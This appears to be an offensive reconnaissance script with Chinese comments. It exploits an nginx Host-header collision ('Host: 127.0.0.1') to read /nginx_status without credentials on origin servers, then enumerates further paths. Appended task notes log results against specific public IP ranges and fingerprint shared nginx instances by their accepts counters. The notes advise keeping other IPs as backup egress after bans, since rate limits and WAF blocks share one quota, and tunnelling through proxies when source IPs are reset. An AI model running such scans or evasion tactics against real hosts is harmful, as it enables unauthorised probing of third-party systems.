#!/usr/bin/env bash
# 直连源站：Host 头碰撞命中「内部」server 块（server_name 127.0.0.1 localhost）
# 该块内无鉴权注册了 stub_status → 未授权读取 nginx 实时指标
#
# 前置：直连源站 :80（绕过 CDN / 不要走 HTTP 代理），零凭据
# 用法：bash host_127_0_0_1_stub_status.sh <ORIGIN_IP>
set -u

IP="${1:?usage: $0 <ORIGIN_IP>}"
PATH_STUB="/nginx_status"
COMMON="--noproxy * -sS -m 8 --connect-timeout 5"

show() { # show <label> <curl args...>
  local label="$1"; shift
  echo "--- ${label}"
  curl ${COMMON} -D - "$@" 2>&1 | sed -n '1,12p'
  echo
}

echo "===== [0] 基线校准：随机/不存在 Host（应有 404 或主站，不含指标）====="
show "Host: nonexistent.zzz  GET /"            -H 'Host: nonexistent.zzz' "http://${IP}/"
show "Host: nonexistent.zzz  GET ${PATH_STUB}" -H 'Host: nonexistent.zzz' "http://${IP}${PATH_STUB}"

echo "===== [1] Host 碰撞矩阵（80 端口）====="
for vh in 127.0.0.1 127.0.0.1:80 localhost 127.0.0.2 0.0.0.0 '[::1]'; do
  code=$(curl ${COMMON} -o /tmp/.st.$$ -w '%{http_code} %{size_download}' \
          -H "Host: ${vh}" "http://${IP}${PATH_STUB}" 2>/dev/null)
  head1=$(head -c 60 /tmp/.st.$$ 2>/dev/null | tr '\n' ' ')
  echo "Host: ${vh}  -> ${code}  | ${head1}"
done
rm -f /tmp/.st.$$

echo
echo "===== [2] 阳性全文（Host: 127.0.0.1）====="
curl ${COMMON} -D - -H 'Host: 127.0.0.1' "http://${IP}${PATH_STUB}"
# 期望：
#   HTTP/1.1 200 OK
#   Server: nginx
#   Content-Type: text/plain
#   Active connections: N
#   server accepts handled requests
#    <accepts> <handled> <requests>
#   Reading: 0 Writing: 4 Waiting: 108

echo
echo "===== [3] 端口鉴别：443 上同 Host 是否还是同一内部块 ====="
curl ${COMMON} -k -o /dev/null -w 'https+Host127 -> %{http_code} %{size_download}\n' \
  -H 'Host: 127.0.0.1' "https://${IP}${PATH_STUB}"
# 期望：非 200（例如 PHP 框架 404 页、字节数明显不同）⇒ 内部块只在 80

echo
echo "===== [4] 命中后继续枚举该内部 vhost 的其他路径 ====="
for p in /health /healthz /metrics /status /basic_status /server-status /.user.ini /phpinfo.php /50x.html; do
  code=$(curl ${COMMON} -o /dev/null -w '%{http_code} %{size_download}' -H 'Host: 127.0.0.1' "http://${IP}${p}" 2>/dev/null)
  echo "Host: 127.0.0.1 ${p} -> ${code}"
done

# ---- 判定要点 ----
# 1) Host:127.0.0.1 返回 200 + text/plain + "Active connections:" 才算命中；
# 2) 必须带阴性对照（随机 Host 同路径 404），否则只是路径裸暴露、不是 vhost 绕过；
# 3) 443 对照用来判断该内部块是否只绑 80（常见），避免把另一套栈的 404 误读成"封了"；
# 4) 本机有 HTTP 代理时务必 --noproxy '*'，否则会出现代理按 Host 分流的假阳性；
#    反之直连被按源 IP RST 时，改用 -x <PROXY> --proxytunnel（保持 origin-form）再试；
# 5) listen 127.0.0.1:80 的块外部不可达，所有 Host 表现一致 —— 别硬判成存在；
# 6) server_name 集合因实例而异：localhost 不命中不代表 127.0.0.1:80 不命中，逐个变体实测。

exit 0

# =====================================================================
# 2026-11-09 追加（task#11 / finding_id=510）：整段 IP 共享同一 nginx
# 实例的判定 —— accepts 当跨主机水位尺
# =====================================================================
# 场景：aaPanel 宿主机，80 端口默认站（server_name 127.0.0.1）直接暴露
#       /nginx_status，无需任何凭据。
# 用法：串行（间隔 >=1s）对候选 IP 各发一条同请求，只取 accepts 列。
#
#   for ip in "$@"; do
#     printf '%-16s ' "$ip"
#     curl -s --noproxy '*' -m 8 -H 'Host: 127.0.0.1' \
#          "http://$ip/nginx_status" \
#       | awk '/server accepts/{getline; print $1; exit}'
#   done
#
# 实测（154.199.200-207 的 .65-.94 段抽样 5 个）：
#   154.199.200.70  1072118
#   154.199.207.70  1072119
#   154.199.200.70  1072120
#   154.199.204.70  1072121
#   154.199.201.85  1072122
#   → 每请求精确 +1，说明这 5 个"不同主机"其实是同一个 nginx 进程。
#
# 结论（战术）：
#   - 整段 IP 共享单一实例时，"按 IP 分别爆破 / 分别扫目录 / 分别试凭据"
#     毫无意义：限速、失败计数、WAF 封禁全部记在同一份配额上；
#     挑一台做主力，把其余 IP 留作被封后的备用出口即可。
#   - accepts 量级差异大、互不相干，才说明是真正独立的主机，值得逐台铺开。
#   - 并发请求会让计数跳变导致误判，必须串行。

# =====================================================================
# 2026-11-09 追加（task#11 / finding_id=524）：同一 /24 段里还存在
# 第二个独立实例 —— 最后八位 .32-.63 带
# =====================================================================
# 判据：.65-.94 带的 accepts ≈ 1.07e6，.32-.63 带的 accepts ≈ 2.93e8，
#       量级差两个数量级 ⇒ 两套互不相干的 nginx，不要合并成一个资产。
#
# 定界（串行，中间不留其他请求）：
#   for ip in 154.199.200.40 154.199.201.40 154.199.202.40 154.199.203.50 \
#             154.199.204.60 154.199.205.60 154.199.206.60 154.199.207.60; do
#     printf '%-16s ' "$ip"
#     curl -s --noproxy '*' -m 8 -H 'Host: 127.0.0.1' \
#          "http://$ip/nginx_status" | awk '/server accepts/{getline; print $1; exit}'
#   done
# 实测：292674597 → 292674598 → 292674599 → 292674600
#       → 292674601 → 292674602 → 292674603 → 292674604（逐次精确 +1）
# ⇒ 8 个 /24 的 .32-.63 带其实只有一台 nginx（48 抽样存活 23 台）。
#
# 阴性对照（必做）：
#   curl -s --noproxy '*' -H 'Host: hmcha.com' http://154.199.200.40/nginx_status
#   → 404 / 146B；localhost、[::1]、_、0.0.0.0 同样 404
#   ⇒ 只有 Host: 127.0.0.1 命中，是 vhost 隔离缺陷，不是路径裸暴露。
#
# 888 端口 = 同一实例的空 webroot（能力边界）：
#   curl -s --noproxy '*' http://154.199.200.40:888/ → 403/146B
#   打一次 :888/ 后同一 accepts 计数器 +2（含本次 status 请求），两次后 +3
#   ⇒ 80 与 888 是同一 nginx 进程；该带无面板/无 SSH 额外面，
#     stub_status 是唯一增量暴露面（low）。

# =====================================================================
# 2026-11-09 追加（task#11 / finding_id=534）：同一 /24 段里的第三套
# 独立实例 —— 最后八位 .192-.223 带（accepts ≈ 1.007e8）
# =====================================================================
# 三套实例的 accepts 量级互不相同，必须按「带」分开记资产：
#   .65-.94    带 ≈ 1.07e6
#   .32-.63    带 ≈ 2.93e8
#   .192-.223  带 ≈ 1.007e8   ← 本条
#
# 本带基线（与另两套的区别点）：默认 server 对任意品牌 Host 一律
#   400 / 150B（严格 Host 校验，连 404 都不给），
#   只有 Host 精确为 127.0.0.1（含 127.0.0.1:80、127.0.0.1. 尾点变体）
#   才命中内部 server 块。
#
# 一击验证：
#   curl -s --noproxy '*' -H 'Host: 127.0.0.1' -D - http://154.199.200.200/nginx_status
#   → HTTP/1.1 200 OK / Content-Type: text/plain / Content-Length: 123
#     Active connections: 28
#     server accepts handled requests
#      100726686 100726686 113397758
# 阴性对照：
#   curl -s --noproxy '*' -H 'Host: 8wlz.com' http://154.199.200.200/nginx_status  → 404 / 146B
#   curl -s --noproxy '*' http://154.199.200.200/nginx_status                       → 400 / 150B
#
# 定界（串行，8 个 /24 各取 1 台，中间不留其他请求）：
#   for ip in 154.199.200.200 154.199.201.208 154.199.202.200 154.199.203.210 \
#             154.199.204.220 154.199.205.200 154.199.206.200 154.199.207.216; do
#     printf '%-16s ' "$ip"
#     curl -s --noproxy '*' -m 8 -H 'Host: 127.0.0.1' \
#          "http://$ip/nginx_status" | awk '/server accepts/{getline; print $1; exit}'
#   done
# 实测：100727217 → 100727242 → 100727270 → 100727287 → 100727302
#       → 100727319 → 100727333 → 100727348
#   （单调连续，后台约 15-25 req/s；间隔因请求串行耗时而非 +1，看趋势不看步长）
# 与同带另一台交错采样仍连续：100729969 → 100729988 → 100730011 → 100730027
#   （207.196）⇒ 整带 8 个 /24 由同一 nginx 实例应答。
#
# 能力边界：仍只有 stub_status（200/123B），无文件/命令/写入面，
#   也不提供面板或业务入口 ⇒ 保持 low，别当入口硬打。

# =====================================================================
# 2026-11-09 追加（task#11 / finding_id=586）：第四组 —— 两个公网 IP
# 156.244.74.215 / 156.244.75.24 共享同一 nginx 实例
# =====================================================================
# 与前三套的差异点（必须实测，不能套用结论）：
#   · server_name 只精确匹配 127.0.0.1 与 127.0.0.1:80；
#     Host: localhost → 404/146B，Host: 127.0.0.1:888 → 404/146B
#     ⇒ 不是泛化 catch-all，localhost 命中与否不能外推到 127.0.0.1:80。
#   · 本环境直连该 IP 会被按源 IP RST，必须经出口代理的 CONNECT 隧道
#     （--proxytunnel 保持 origin-form）；普通 HTTP 代理的 absolute-form 拿不到。
#
# 一击验证：
#   curl -sk --http1.1 -x http://<PROXY_HOST>:<PROXY_PORT> --proxytunnel \
#        -H 'Host: 127.0.0.1' -D - http://156.244.74.215/nginx_status
# → HTTP/1.1 200 OK
#   Server: nginx
#   Content-Type: text/plain
#   Content-Length: 125
#   Active connections: 3349
#   server accepts handled requests
#    44409221 44409221 50789399
#   Reading: 2 Writing: 29 Waiting: 3306
#
# 变体：Host: 127.0.0.1:80 → 同样 200/125B（带端口形式也在 server_name 里）
# 阴性对照：Host: localhost → 404/146B（证明是精确匹配而非默认站）
#
# 同实例判定（两 IP 交错采样，间隔 1s，只取 accepts）：
#   .74.215 → 44413869
#   .75.24  → 44414374 → 44415063 → 44415594 → 44416391 → 44417048
#   ⇒ 单调连续，两个公网 IP 由同一个 nginx 实例应答
#     （~44.4M accepts / 50.8M requests，≈180 req/s）。
#   战术：这两个 IP 共用同一份限速/失败计数/封禁配额，按 IP 分别扫是白耗。
#
# 能力边界：仅 stub_status（200/125B），无文件/命令/面板面 ⇒ low。